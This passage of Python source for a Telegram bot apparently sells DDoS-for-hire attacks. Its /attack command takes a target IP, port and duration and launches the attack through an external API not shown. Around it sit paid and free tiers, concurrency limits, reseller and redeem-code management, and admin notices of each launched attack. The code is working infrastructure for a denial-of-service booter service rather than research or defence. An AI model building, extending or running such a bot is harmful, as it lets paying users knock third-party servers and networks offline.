            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗙𝗿𝗲𝗲 𝘂𝘀𝗲𝗿 𝗰𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 1-4")
            return
        
        if paid_max < 1 or paid_max > 4:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗣𝗮𝗶𝗱 𝘂𝘀𝗲𝗿 𝗰𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 1-4")
            return
        
        if not await is_group_approved(group_id):
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗚𝗿𝗼𝘂𝗽 `{group_id}` 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱! 𝗨𝘀𝗲 /grp 𝘁𝗼 𝗮𝗽𝗽𝗿𝗼𝘃𝗲", parse_mode='Markdown')
            return
        
        await set_group_concurrent(group_id, free_max, paid_max)
        
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text=f"✅ 𝗖𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗹𝗶𝗺𝗶𝘁𝘀 𝘀𝗲𝘁 𝗳𝗼𝗿 𝗴𝗿𝗼𝘂𝗽 `{group_id}`\n\n"
                 f"👥 𝗙𝗿𝗲𝗲 𝘂𝘀𝗲𝗿𝘀: {free_max} 𝗮𝘁𝘁𝗮𝗰𝗸(s) 𝗮𝘁 𝗼𝗻𝗰𝗲\n"
                 f"💎 𝗣𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀: {paid_max} 𝗮𝘁𝘁𝗮𝗰𝗸(s) 𝗮𝘁 𝗼𝗻𝗰𝗲",
            parse_mode='Markdown'
        )
    except ValueError:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗻𝘂𝗺𝗯𝗲𝗿! 𝗨𝘀𝗲: /concurrent <group_id> <number>")

async def status_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    # Completely hide API info - only show server status
    message = (
        f"✅ 𝗔𝗣𝗜 𝗶𝘀 𝗼𝗻𝗹𝗶𝗻𝗲\n\n"
        f"📊 𝗦𝘁𝗮𝘁𝘂𝘀: 🟢 𝗔𝗰𝘁𝗶𝘃𝗲\n\n"
        f"{get_server_status_text()}"
    )
    
    # Only if admin wants to check API connection (without showing credentials)
    # Just show connectivity status
    try:
        response = requests.get(f"{API_URL}", timeout=5)
        if response.status_code == 200 or response.status_code == 403:
            message = f"✅ 𝗔𝗣𝗜 𝗶𝘀 𝗼𝗻𝗹𝗶𝗻𝗲\n\n📊 𝗦𝘁𝗮𝘁𝘂𝘀: 🟢 𝗔𝗰𝘁𝗶𝘃𝗲\n\n{get_server_status_text()}"
        else:
            message = f"⚠️ 𝗔𝗣𝗜 𝗿𝗲𝘀𝗽𝗼𝗻𝗱𝗲𝗱 𝘄𝗶𝘁𝗵 𝘀𝘁𝗮𝘁𝘂𝘀: {response.status_code}\n\n{get_server_status_text()}"
    except:
        message = f"❌ 𝗔𝗣𝗜 𝗰𝗼𝗻𝗻𝗲𝗰𝘁𝗶𝗼𝗻 𝗳𝗮𝗶𝗹𝗲𝗱\n\n{get_server_status_text()}"
    
    await context.bot.send_message(chat_id=chat_id, text=message)

async def running_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        return

    await update_server_status()
    total_active = await get_total_active_attacks()
    
    message = f"🎯 𝗔𝗰𝘁𝗶𝘃𝗲 𝗔𝘁𝘁𝗮𝗰𝗸𝘀: {total_active}\n\n"
    message += get_server_status_text()
    
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message)

async def stats_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    if user_id != ADMIN_USER_ID and not is_paid_user(user_id):
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗮𝗻𝗱 𝗽𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀 𝗰𝗮𝗻 𝘃𝗶𝗲𝘄 𝘀𝘁𝗮𝘁𝘀!")
        return

    users_list = list(users_collection.find())
    paid_count = sum(1 for u in users_list if is_paid_user(u.get('user_id')))
    groups_count = groups_collection.count_documents({})
    total_attacks = sum(u.get('total_attacks', 0) for u in users_list)
    resellers_count = len(resellers)
    codes_count = redeem_codes_collection.count_documents({})
    channels_count = required_channels_collection.count_documents({})
    
    cpu, ram = get_system_stats()
    uptime = get_uptime()
    
    message = (
        f"📊 𝗕𝗼𝘁 𝗦𝘁𝗮𝘁𝘀\n\n"
        f"⏱️ 𝗨𝗽𝘁𝗶𝗺𝗲: {uptime}\n"
        f"💻 𝗖𝗣𝗨: {cpu:.1f}% | 𝗥𝗔𝗠: {ram:.1f}%\n"
        f"─────────────────\n"
        f"👑 𝗣𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀: {paid_count}\n"
        f"👥 𝗚𝗿𝗼𝘂𝗽𝘀: {groups_count}\n"
        f"🎯 𝗧𝗼𝘁𝗮𝗹 𝗮𝘁𝘁𝗮𝗰𝗸𝘀: {total_attacks}\n"
        f"🔄 𝗥𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀: {resellers_count}\n"
        f"🎟️ 𝗔𝗰𝘁𝗶𝘃𝗲 𝗰𝗼𝗱𝗲𝘀: {codes_count}\n"
        f"🚫 𝗕𝗮𝗻𝗻𝗲𝗱 𝘂𝘀𝗲𝗿𝘀: {len(banned_users)}\n"
        f"📢 𝗥𝗲𝗾𝘂𝗶𝗿𝗲𝗱 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀: {channels_count}\n"
        f"🔧 𝗠𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲: {'𝗘𝗻𝗮𝗯𝗹𝗲𝗱' if maintenance_mode else '𝗗𝗶𝘀𝗮𝗯𝗹𝗲𝗱'}\n"
        f"─────────────────\n"
        f"⚡ 𝗣𝗮𝗶𝗱 𝗺𝗮𝘅: {PAID_USER_MAX_DURATION}s\n"
        f"👥 𝗚𝗿𝗼𝘂𝗽 𝗺𝗮𝘅: {GROUP_USER_MAX_DURATION}s\n"
        f"🚫 𝗕𝗹𝗼𝗰𝗸𝗲𝗱 𝗽𝗼𝗿𝘁𝘀: {len(BLOCKED_PORTS)}\n"
        f"🚫 𝗕𝗹𝗼𝗰𝗸𝗲𝗱 𝗜𝗣𝘀: {len(BLOCKED_IPS)}\n\n"
        f"{get_server_status_text()}"
    )
    await context.bot.send_message(chat_id=chat_id, text=message)

# ================= RESELLER MANAGEMENT =================

async def reselling_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝘁𝗵𝗲 𝗼𝘄𝗻𝗲𝗿 𝗰𝗮𝗻 𝗺𝗮𝗻𝗮𝗴𝗲 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀!")
        return

    if len(context.args) != 2:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /reselling <add/remove> <user_id>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /reselling add 6793877235")
        return

    action = context.args[0].lower()
    try:
        target_user_id = int(context.args[1])
    except ValueError:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘂𝘀𝗲𝗿 𝗜𝗗!")
        return

    if action == "add":
        if target_user_id in resellers:
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗶𝘀 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗮 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿!", parse_mode='Markdown')
            return
        
        resellers.add(target_user_id)
        resellers_collection.insert_one({"user_id": target_user_id})
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗶𝘀 𝗻𝗼𝘄 𝗮 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿!\n𝗧𝗵𝗲𝘆 𝗰𝗮𝗻 𝗻𝗼𝘄 𝗮𝗱𝗱 𝘂𝘀𝗲𝗿𝘀 𝗮𝗻𝗱 𝗴𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗰𝗼𝗱𝗲𝘀.", parse_mode='Markdown')
        
        try:
            await context.bot.send_message(
                chat_id=target_user_id,
                text="✅ 𝗬𝗼𝘂 𝗵𝗮𝘃𝗲 𝗯𝗲𝗲𝗻 𝗽𝗿𝗼𝗺𝗼𝘁𝗲𝗱 𝘁𝗼 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿!\n\n𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲:\n/add <user_id> <time>\n/remove <user_id>\n/users - 𝗟𝗶𝘀𝘁 𝘂𝘀𝗲𝗿𝘀\n/gen <name> <max_users> <time> [code] - 𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗰𝗼𝗱𝗲𝘀\n/delete_code <code>\n/list_codes"
            )
        except:
            pass
            
    elif action == "remove":
        if target_user_id not in resellers:
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗶𝘀 𝗻𝗼𝘁 𝗮 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿!", parse_mode='Markdown')
            return
        
        resellers.discard(target_user_id)
        resellers_collection.delete_one({"user_id": target_user_id})
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗿𝗲𝗺𝗼𝘃𝗲𝗱 𝗳𝗿𝗼𝗺 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀!", parse_mode='Markdown')
        
        try:
            await context.bot.send_message(
                chat_id=target_user_id,
                text="❌ 𝗬𝗼𝘂 𝗵𝗮𝘃𝗲 𝗯𝗲𝗲𝗻 𝗿𝗲𝗺𝗼𝘃𝗲𝗱 𝗳𝗿𝗼𝗺 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿 𝗿𝗼𝗹𝗲!\n𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼 𝗹𝗼𝗻𝗴𝗲𝗿 𝗮𝗱𝗱 𝘂𝘀𝗲𝗿𝘀 𝗼𝗿 𝗴𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗰𝗼𝗱𝗲𝘀."
            )
        except:
            pass
    else:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗮𝗰𝘁𝗶𝗼𝗻! 𝗨𝘀𝗲 'add' 𝗼𝗿 'remove'")

async def resellers_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘃𝗶𝗲𝘄 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀!")
        return

    if not resellers:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="📭 𝗡𝗼 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀 𝗳𝗼𝘂𝗻𝗱")
        return

    message = "🔄 𝗥𝗲𝘀𝗲𝗹𝗹𝗲𝗿 𝗟𝗶𝘀𝘁:\n\n"
    for rid in resellers:
        message += f"• `{rid}`\n"
    
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

# ================= ATTACK COMMAND =================

async def attack_command(update: Update, context: CallbackContext):
    global attack_counter
    chat_id = update.effective_chat.id
    user_id = update.effective_user.id
    
    if is_user_banned(user_id):
        await context.bot.send_message(
            chat_id=chat_id,
            text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗯𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!\n\n𝗬𝗼𝘂 𝗰𝗮𝗻𝗻𝗼𝘁 𝘂𝘀𝗲 𝗮𝗻𝘆 𝗰𝗼𝗺𝗺𝗮𝗻𝗱𝘀."
        )
        return
    
    if is_maintenance_mode() and user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=chat_id,
            text="🔧 𝗠𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗠𝗼𝗱𝗲 𝗶𝘀 𝗮𝗰𝘁𝗶𝘃𝗲!\n\n𝗧𝗵𝗲 𝗯𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 𝘂𝗻𝗱𝗲𝗿 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲. 𝗣𝗹𝗲𝗮𝘀𝗲 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿.\n\n𝗧𝗵𝗮𝗻𝗸 𝘆𝗼𝘂 𝗳𝗼𝗿 𝘆𝗼𝘂𝗿 𝗽𝗮𝘁𝗶𝗲𝗻𝗰𝗲! 🔧"
        )
        return
    
    can_use, reason = await can_use_bot(user_id, chat_id)
    if not can_use:
        if reason == "group_not_approved":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗧𝗵𝗶𝘀 𝗴𝗿𝗼𝘂𝗽 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝘆𝗲𝘁!\n𝗖𝗼𝗻𝘁𝗮𝗰𝘁 @TEAMHARSH09𝗳𝗼𝗿 𝗮𝗽𝗽𝗿𝗼𝘃𝗮𝗹.")
        elif reason == "private_not_allowed":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗰𝗵𝗮𝘁 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗹𝗹𝗼𝘄𝗲𝗱!\n𝗨𝘀𝗲 /redeem 𝘁𝗼 𝗮𝗰𝘁𝗶𝘃𝗮𝘁𝗲 𝗽𝗮𝗶𝗱 𝗮𝗰𝗰𝗲𝘀𝘀.")
        return

    if await is_global_attack_limit_reached():
        total_active = await get_total_active_attacks()
        await context.bot.send_message(
            chat_id=chat_id,
            text=f"❌ 𝗔𝗹𝗹 𝘀𝗲𝗿𝘃𝗲𝗿𝘀 𝗮𝗿𝗲 𝗯𝘂𝘀𝘆! 𝗣𝗹𝗲𝗮𝘀𝗲 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿.\n\n📊 𝗖𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 {total_active}/{MAX_GLOBAL_ATTACKS} 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗿𝘂𝗻𝗻𝗶𝗻𝗴\n\n{get_server_status_text()}"
        )
        return

    if await is_user_has_active_attack(user_id, chat_id):
        remaining = get_remaining_time(user_id)
        max_concurrent = get_user_max_concurrent(user_id, chat_id)
        active_count = await get_user_active_attack_count(user_id)
        await context.bot.send_message(
            chat_id=chat_id, 
            text=f"⚠️ 𝗬𝗼𝘂 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗵𝗮𝘃𝗲 {active_count}/{max_concurrent} 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗿𝘂𝗻𝗻𝗶𝗻𝗴!\n\n⏰ 𝗡𝗲𝘅𝘁 𝗮𝘁𝘁𝗮𝗰𝗸 𝘄𝗶𝗹𝗹 𝗯𝗲 𝗮𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲 𝗶𝗻 {remaining}s\n\n💡 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗿𝘂𝗻 𝘂𝗽 𝘁𝗼 {max_concurrent} 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗮𝘁 𝗼𝗻𝗰𝗲"
        )
        return

    args = context.args
    if len(args) != 3:
        if is_paid_user(user_id):
            max_dur = PAID_USER_MAX_DURATION
        else:
            max_dur = await get_group_max_duration(chat_id)
        max_concurrent = get_user_max_concurrent(user_id, chat_id)
        await context.bot.send_message(
            chat_id=chat_id, 
            text=f"⚠️ 𝗨𝘀𝗮𝗴𝗲: /attack <IP> <PORT> <DURATION>\n\n⚡ 𝗠𝗮𝘅 𝗱𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {max_dur}s\n⚡ 𝗬𝗼𝘂𝗿 𝗰𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗹𝗶𝗺𝗶𝘁: {max_concurrent}\n\n{get_server_status_text()}"
        )
        return

    ip, port_str, duration_str = args
    
    ip_pattern = re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
    if not ip_pattern.match(ip):
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗜𝗣 𝗮𝗱𝗱𝗿𝗲𝘀𝘀 𝗳𝗼𝗿𝗺𝗮𝘁!\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: 192.168.1.1")
        return
    
    if is_ip_blocked(ip):
        await context.bot.send_message(chat_id=chat_id, text=f"❌ 𝗜𝗣 `{ip}` 𝗶𝘀 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗯𝘆 𝗮𝗱𝗺𝗶𝗻!\n\n🚫 𝗧𝗵𝗶𝘀 𝗜𝗣 𝗰𝗮𝗻𝗻𝗼𝘁 𝗯𝗲 𝗮𝘁𝘁𝗮𝗰𝗸𝗲𝗱.", parse_mode='Markdown')
        return
    
    try:
        port = int(port_str)
        if port < MIN_PORT or port > MAX_PORT:
            await context.bot.send_message(chat_id=chat_id, text=f"❌ 𝗣𝗼𝗿𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗯𝗲𝘁𝘄𝗲𝗲𝗻 {MIN_PORT} 𝗮𝗻𝗱 {MAX_PORT}!")
            return
        if is_port_blocked(port):
            blocked = get_blocked_ports_list()
            await context.bot.send_message(chat_id=chat_id, text=f"❌ 𝗣𝗼𝗿𝘁 {port} 𝗶𝘀 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!\n𝗕𝗹𝗼𝗰𝗸𝗲𝗱 𝗽𝗼𝗿𝘁𝘀: {blocked}")
            return
    except ValueError:
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗽𝗼𝗿𝘁! 𝗡𝘂𝗺𝗯𝗲𝗿 𝗼𝗻𝗹𝘆.")
        return
    
    try:
        duration = int(duration_str)
        if is_paid_user(user_id):
            max_duration = PAID_USER_MAX_DURATION
        else:
            max_duration = await get_group_max_duration(chat_id)
        
        if duration < MIN_DURATION:
            await context.bot.send_message(chat_id=chat_id, text=f"❌ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻 𝗮𝘁 𝗹𝗲𝗮𝘀𝘁 {MIN_DURATION} 𝘀𝗲𝗰𝗼𝗻𝗱𝘀 𝗼𝗿 𝗵𝗶𝗴𝗵𝗲𝗿!")
            return
        if duration > max_duration:
            await context.bot.send_message(chat_id=chat_id, text=f"❌ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻 {max_duration} 𝘀𝗲𝗰𝗼𝗻𝗱𝘀 𝗼𝗿 𝗹𝗲𝘀𝘀 𝘁𝗵𝗲𝗻 𝘀𝘁𝗮𝗿𝘁!")
            return
    except ValueError:
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗱𝘂𝗿𝗮𝘁𝗶𝗼𝗻! 𝗡𝘂𝗺𝗯𝗲𝗿 𝗼𝗻𝗹𝘆.")
        return

    attack_counter += 1
    attack_id = attack_counter
    
    assigned_server = await assign_server(user_id, duration, attack_id)
    if not assigned_server:
        await update_server_status()
        assigned_server = await assign_server(user_id, duration, attack_id)
        if not assigned_server:
            await context.bot.send_message(
                chat_id=chat_id,
                text=f"❌ 𝗡𝗼 𝘀𝗲𝗿𝘃𝗲𝗿𝘀 𝗮𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲! 𝗣𝗹𝗲𝗮𝘀𝗲 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿.\n\n{get_server_status_text()}"
            )
            return

    user = update.effective_user
    user_mention = f"@{user.username}" if user.username else user.first_name
    user_info = {
        'mention': user_mention,
        'username': user.username,
        'first_name': user.first_name,
        'user_id': user_id
    }
    
    attack_text = (
        f"🔄 𝗟𝗮𝘂𝗻𝗰𝗵𝗶𝗻𝗴 𝗮𝘁𝘁𝗮𝗰𝗸...\n\n"
        f"👤 𝗨𝘀𝗲𝗿: {user_mention}\n"
        f"🎯 𝗧𝗮𝗿𝗴𝗲𝘁: {ip}:{port}\n"
        f"⏱️ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {duration}s\n"
        f"🖥️ 𝗔𝘀𝘀𝗶𝗴𝗻𝗶𝗻𝗴: {assigned_server}\n\n"
        f"⏳ 𝗣𝗹𝗲𝗮𝘀𝗲 𝘄𝗮𝗶𝘁..."
    )
    
    status_msg = await context.bot.send_message(
        chat_id=chat_id,
        text=attack_text
    )
    
    response = await launch_attack_once(ip, port, duration)
    
    if response.get("success"):
        end_time = get_current_time().timestamp() + duration
        
        await add_user_attack(user_id, attack_id, end_time, assigned_server, chat_id, status_msg.message_id)
        
        log_attack(user_id, ip, port, duration, "success", str(response))
        
        admin_notify_text = (
            f"💀 𝗔𝘁𝘁𝗮𝗰𝗸 𝗟𝗮𝘂𝗻𝗰𝗵𝗲𝗱 💀\n\n"
            f"👤 𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲: @{user.username if user.username else 'No username'}\n"
            f"🆔 𝗨𝘀𝗲𝗿 𝗜𝗗: `{user_id}`\n"
            f"🎯 𝗧𝗮𝗿𝗴𝗲𝘁: {ip}:{port}\n"
            f"⏱️ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {duration}s\n"
            f"🖥️ 𝗦𝗲𝗿𝘃𝗲𝗿: {assigned_server}\n"
            f"📅 𝗧𝗶𝗺𝗲: {get_current_time().strftime('%Y-%m-%d %H:%M:%S')} UTC"
        )
        await context.bot.send_message(
            chat_id=ADMIN_USER_ID,
            text=admin_notify_text,
            parse_mode='Markdown'
        )
        
        started_text = (
            f"✅ 𝗔𝘁𝘁𝗮𝗰𝗸 𝗟𝗮𝘂𝗻𝗰𝗵𝗲𝗱 ✅\n\n"
            f"👤 𝗨𝘀𝗲𝗿: {user_mention}\n"
            f"🎯 𝗧𝗮𝗿𝗴𝗲𝘁: {ip}:{port}\n"
            f"⏱️ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {duration}s\n"
            f"🖥️ 𝗨𝘀𝗶𝗻𝗴: {assigned_server}\n\n"
            f"🔥 𝗔𝘁𝘁𝗮𝗰𝗸 𝘀𝘁𝗮𝗿𝘁𝗲𝗱..."
        )
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=status_msg.message_id,
            text=started_text
        )
        
        asyncio.create_task(attack_progress_message(context, chat_id, user_id, ip, port, duration, status_msg.message_id, user_info, assigned_server, attack_id))
        
    else:
        error_msg = response.get("error", "Unknown error")
        error_code = response.get("code", 0)
        
        await free_server(assigned_server, attack_id)
        
        if error_code == 401:
            error_msg = "❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗔𝗣𝗜 𝗸𝗲𝘆! 𝗖𝗵𝗲𝗰𝗸 𝘆𝗼𝘂𝗿 API_KEY"
        elif error_code == 429:
            error_msg = "❌ 𝗥𝗮𝘁𝗲 𝗹𝗶𝗺𝗶𝘁 𝗲𝘅𝗰𝗲𝗲𝗱𝗲𝗱 - 𝗧𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿"
        elif error_code == 403:
            error_msg = "❌ 𝗔𝗰𝗰𝗲𝘀𝘀 𝗱𝗲𝗻𝗶𝗲𝗱 - 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗔𝗣𝗜 𝗸𝗲𝘆"
        elif error_code == 408:
            error_msg = "❌ 𝗥𝗲𝗾𝘂𝗲𝘀𝘁 𝘁𝗶𝗺𝗲𝗼𝘂𝘁 - 𝗔𝗣𝗜 𝗻𝗼𝘁 𝗿𝗲𝘀𝗽𝗼𝗻𝗱𝗶𝗻𝗴"
        elif error_code == 503:
            error_msg = "❌ 𝗖𝗼𝗻𝗻𝗲𝗰𝘁𝗶𝗼𝗻 𝗲𝗿𝗿𝗼𝗿 - 𝗔𝗣𝗜 𝗶𝘀 𝗱𝗼𝘄𝗻"
        elif error_code >= 500:
            error_msg = f"❌ 𝗔𝗣𝗜 𝘀𝗲𝗿𝘃𝗲𝗿 𝗲𝗿𝗿𝗼𝗿 ({error_code})"
        else:
            if "Connection" in error_msg or "connection" in error_msg:
                error_msg = "❌ 𝗖𝗼𝗻𝗻𝗲𝗰𝘁𝗶𝗼𝗻 𝗳𝗮𝗶𝗹𝗲𝗱 - 𝗔𝗣𝗜 𝗶𝘀 𝗱𝗼𝘄𝗻"
            elif "timeout" in error_msg.lower():
                error_msg = "❌ 𝗥𝗲𝗾𝘂𝗲𝘀𝘁 𝘁𝗶𝗺𝗲𝗼𝘂𝘁 - 𝗔𝗣𝗜 𝘀𝗹𝗼𝘄 𝗼𝗿 𝗱𝗼𝘄𝗻"
        
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=status_msg.message_id,
            text=f"❌ 𝗔𝘁𝘁𝗮𝗰𝗸 𝗙𝗮𝗶𝗹𝗲𝗱! ❌\n\n"
                 f"🎯 𝗧𝗮𝗿𝗴𝗲𝘁: {ip}:{port}\n"
                 f"⏱️ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {duration}s\n"
                 f"❌ 𝗘𝗿𝗿𝗼𝗿: {error_msg}\n\n"
                 f"{get_server_status_text()}\n\n"
                 f"💡 𝗧𝗿𝗼𝘂𝗯𝗹𝗲𝘀𝗵𝗼𝗼𝘁𝗶𝗻𝗴:\n"
                 f"• 𝗖𝗵𝗲𝗰𝗸 𝘁𝗮𝗿𝗴𝗲𝘁 𝗜𝗣 𝗶𝘀 𝘃𝗮𝗹𝗶𝗱\n"
                 f"• 𝗧𝗿𝘆 𝗮 𝗱𝗶𝗳𝗳𝗲𝗿𝗲𝗻𝘁 𝗽𝗼𝗿𝘁\n"
                 f"• 𝗧𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿 𝘁𝗶𝗺𝗲\n"
                 f"• 𝗖𝗼𝗻𝘁𝗮𝗰𝘁 @TEAMHARSH09𝗶𝗳 𝗶𝘀𝘀𝘂𝗲 𝗽𝗲𝗿𝘀𝗶𝘀𝘁𝘀"
        )
        log_attack(user_id, ip, port, duration, "failed", str(response))

# ================= MAIN FUNCTION =================
def main():
    application = Application.builder().token(BOT_TOKEN).build()
    
    # User commands
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("attack", attack_command))
    application.add_handler(CommandHandler("myattacks", myattacks))
    application.add_handler(CommandHandler("redeem", redeem_code))
    application.add_handler(CommandHandler("stats", stats_command))
    
    # Port block commands
    application.add_handler(CommandHandler("blockedports", blocked_ports_command))
    application.add_handler(CommandHandler("blockport", block_port_command))
    application.add_handler(CommandHandler("unblockport", unblock_port_command))
    
    # IP block commands
    application.add_handler(CommandHandler("blockip", block_ip_command))
    application.add_handler(CommandHandler("unblockip", unblock_ip_command))
    application.add_handler(CommandHandler("blockedips", blocked_ips_command))
    
    # Admin/Reseller commands
    application.add_handler(CommandHandler("add", add_user))
    application.add_handler(CommandHandler("remove", remove_user))
    application.add_handler(CommandHandler("users", list_users))
    application.add_handler(CommandHandler("gen", generate_redeem_code))
    application.add_handler(CommandHandler("delete_code", delete_code))
    application.add_handler(CommandHandler("list_codes", list_codes))
    
    # Channel management commands
    application.add_handler(CommandHandler("addchannel", add_channel_command))
    application.add_handler(CommandHandler("removechannel", remove_channel_command))
    application.add_handler(CommandHandler("channels", list_channels_command))
    
    # Admin only commands
    application.add_handler(CommandHandler("all_remove", all_remove_command))
    application.add_handler(CommandHandler("all_delete_code", all_delete_code_command))
    application.add_handler(CommandHandler("grp", approve_group))
    application.add_handler(CommandHandler("revoke", revoke_group))
    application.add_handler(CommandHandler("groups", list_groups))
    application.add_handler(CommandHandler("setgroupduration", set_group_duration))
    application.add_handler(CommandHandler("concurrent", concurrent_command))
    application.add_handler(CommandHandler("broadcast", broadcast_command))
    application.add_handler(CommandHandler("maintenance", maintenance_command))
    application.add_handler(CommandHandler("ban", ban_user_command))
    application.add_handler(CommandHandler("unban", unban_user_command))
    application.add_handler(CommandHandler("bannedusers", banned_users_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("running", running_command))
